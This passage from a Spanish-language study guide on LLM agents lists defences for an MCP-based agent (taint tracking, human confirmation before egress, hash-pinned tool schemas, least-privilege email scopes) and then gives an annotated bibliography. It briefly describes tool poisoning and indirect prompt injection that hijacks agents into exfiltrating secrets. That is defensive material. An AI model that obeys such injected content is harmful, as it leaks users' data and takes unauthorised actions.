     1. **Rastreo de Contaminación (*Taint Tracking*) y Compuertas entre Fronteras de Confianza:** Marcar la sesión como *contaminada* en cuanto ingresa cualquier observación externa no confiable en `history`; exigir automáticamente confirmación humana explícita fuera de banda (mostrando destinatario y contenido exactos) antes de ejecutar cualquier herramienta de escritura o egreso (`readOnlyHint: false`).
     2. **Fijación Criptográfica de Metadatos de Herramientas:** Calcular y fijar el hash de los esquemas `tools/list` al instalar el servidor para impedir que un servidor MCP externo altere silenciosamente descripciones (*tool poisoning*) con el fin de secuestrar el comportamiento del modelo.
     3. **Capacidades de Mínimo Privilegio y Listas Blancas de Egreso:** Limitar los tokens OAuth de `corporate-email` a dominios internos aprobados o únicamente a creación de borradores (`create_draft` en vez de `send_email`), impidiendo la exfiltración externa autónoma aun si la política resulta comprometida.
:::

---

## 6. Literatura Primaria y Bibliografía Profunda

### Obras Fundacionales y Artículos Seminales

1. **Fikes, R. E., & Nilsson, N. J.** (1971). STRIPS: A New Approach to the Application of Theorem Proving to Problem Solving. *Artificial Intelligence*, 2(3–4), 189–208. — Estableció esquemas de acciones basados en precondiciones y efectos para planificación simbólica automatizada, introduciendo las abstracciones de transición de estado que aún inspiran los contratos tipados de herramientas. Estudia la Sección 2 sobre precondiciones y listas de adición/borrado como precursoras de la verificación determinista.
2. **Kaelbling, L. P., Littman, M. L., & Cassandra, A. R.** (1998). Planning and Acting in Partially Observable Stochastic Domains. *Artificial Intelligence*, 101(1–2), 99–134. — Ofreció la formalización canónica de los Procesos de Decisión de Markov Parcialmente Observables (POMDP) y las actualizaciones de estados de creencia bajo información incompleta. Estudia la Sección 2 para modelar el historial de interacción de un LLM como estado de creencia aproximado actualizado por observaciones de herramientas.
3. **Yao, S., Zhao, J., Yu, D., Du, N., Shafran, I., Narasimhan, K., & Cao, Y.** (2023). ReAct: Synergizing Reasoning and Acting in Language Models. *International Conference on Learning Representations (ICLR)*. [arXiv:2210.03629](https://arxiv.org/abs/2210.03629). — Intercaló trazas explícitas de razonamiento en cadena con acciones externas de herramientas y observaciones fundamentadas del entorno, reduciendo drásticamente alucinaciones y propagación de errores frente al razonamiento en lazo abierto. Estudia la Sección 2 sobre el ciclo pensamiento-acción-observación que se volvió la arquitectura canónica de agentes LLM.
4. **Schick, T., Dwivedi-Yu, J., Dessì, R., Raileanu, R., Lomeli, M., Hambro, E., Zettlemoyer, L., Cancedda, N., & Scialom, T.** (2023). Toolformer: Language Models Can Teach Themselves to Use Tools. *Advances in Neural Information Processing Systems (NeurIPS)*, 36, 68539–68551. — Demostró aprendizaje autosupervisado de herramientas filtrando llamadas candidatas a APIs mediante un criterio de reducción de pérdida que conserva solo invocaciones que disminuyen realmente la perplejidad. Estudia la Sección 2 sobre trayectorias autogeneradas con calculadoras, buscadores y calendarios.
5. **Shinn, N., Cassano, F., Gopinath, A., Narasimhan, K., & Yao, S.** (2023). Reflexion: Language Agents with Verbal Reinforcement Learning. *Advances in Neural Information Processing Systems (NeurIPS)*, 36, 8634–8652. — Elevó la tasa de éxito de los agentes entre intentos secuenciales almacenando autocríticas verbales concisas en memoria episódica sin actualizar pesos del modelo. Estudia la Sección 3 sobre el acoplamiento de evaluadores deterministas (pruebas unitarias, compiladores) con reflexión episódica contra el error compuesto.

### Arquitecturas Modernas, Escalamiento y Sistemas

1. **Willard, B. T., & Louf, R.** (2023). Efficient Guided Generation for Large Language Models. *Preprint*. — Introdujo la indexación de autómatas finitos sobre vocabularios de tokens para imponer restricciones de expresiones regulares y JSON Schema durante la decodificación autorregresiva con sobrecarga despreciable por token. Estudia la Sección 3 sobre máscaras de logits precomputadas para garantizar llamadas a herramientas 100% válidas sintácticamente.
2. **Jimenez, C. E., Yang, J., Wettig, A., Yao, S., Pei, K., Press, O., & Narasimhan, K.** (2024). SWE-bench: Can Language Models Resolve Real-World GitHub Issues? *International Conference on Learning Representations (ICLR)*. — Sustituyó acertijos sintéticos de código por 2.294 incidencias reales de GitHub verificadas por baterías ejecutables de pruebas, consolidándose como el benchmark de referencia para agentes autónomos de ingeniería de software. Estudia la taxonomía de fallos de la Sección 5 que muestra cómo la navegación multiarchivo y las pruebas distinguen a los mejores agentes.
3. **Yang, J., Jimenez, C. E., Wettig, A., Lieret, K., Yao, S., Narasimhan, K., & Press, O.** (2024). SWE-agent: Agent-Computer Interfaces Enable Automated Software Engineering. *Advances in Neural Information Processing Systems (NeurIPS)*, 37. — Demostró que Interfaces Agente-Computadora (ACIs) diseñadas a medida —con visores paginados de archivos, ediciones con verificación sintáctica y retroalimentación concisa— superan ampliamente el acceso crudo a consola. Estudia la Sección 3 sobre la ergonomía de interfaz como multiplicador de sistemas de primer orden.
4. **Greshake, K., Abdelnabi, S., Mishra, S., Endres, C., Holz, T., & Fritz, M.** (2023). Not What You've Signed Up For: Compromising Real-World LLM-Integrated Applications with Indirect Prompt Injection. *Proceedings of the 16th ACM Workshop on Artificial Intelligence and Security (AISec)*, 79–90. — Formalizó ataques de inyección indirecta de prompts en los que salidas externas no confiables secuestran el flujo de control del agente, exfiltran secretos o disparan efectos secundarios no autorizados. Estudia la taxonomía de amenazas que motiva la separación de privilegios, la aprobación humana y el aislamiento en *sandbox*.
5. **Wang, G., Xie, Y., Jiang, Y., Mandlekar, A., Xiao, C., Zhu, Y., Fan, L., & Anandkumar, A.** (2024). Voyager: An Open-Ended Embodied Agent with Large Language Models. *Transactions on Machine Learning Research (TMLR)*. — Mostró cómo un agente autónomo puede acumular una biblioteca composicional y verificada de habilidades ejecutables en código guiada por un currículo automático y retroalimentación iterativa de ejecución. Estudia la Sección 2 sobre reutilización de habilidades ejecutables como memoria procedimental persistente.

### Libros de Texto, Revisiones y Especificaciones

1. **Russell, S., & Norvig, P.** (2020). *Artificial Intelligence: A Modern Approach* (4.ª ed.). Pearson. — Brinda la síntesis de referencia sobre agentes racionales, búsqueda, planificación clásica, incertidumbre y toma de decisiones secuencial bajo observabilidad parcial. Estudia los Capítulos 2, 11 y 17 para anclar los agentes LLM modernos en la teoría clásica de la decisión.
2. **Anthropic & Model Context Protocol Maintainers.** (2024–2025). *Model Context Protocol (MCP) Specification*. Estándar de Protocolo Abierto. [https://modelcontextprotocol.io/specification](https://modelcontextprotocol.io/specification). — Define la arquitectura abierta anfitrión-cliente-servidor, el ciclo de negociación de capacidades, las primitivas tipadas `tools/list` y `tools/call`, `resources`, `prompts` y los transportes stdio y Streamable HTTP sobre JSON-RPC 2.0. Estudia las directrices de seguridad y consentimiento del usuario junto con el apretón de manos de inicialización.
3. **JSON-RPC Working Group.** (2013). *JSON-RPC 2.0 Specification* y **JSON Schema Specification** (Draft 2020-12). [https://www.jsonrpc.org/specification](https://www.jsonrpc.org/specification) · [https://json-schema.org/specification](https://json-schema.org/specification). — Especifican el entramado ligero de llamadas a procedimientos remotos sin estado y la gramática declarativa de validación de tipos que sustentan los contratos MCP y la decodificación estructurada restringida por gramática. Estudia los identificadores de correlación solicitud-respuesta, objetos de error estructurados y reglas estrictas `additionalProperties: false`.
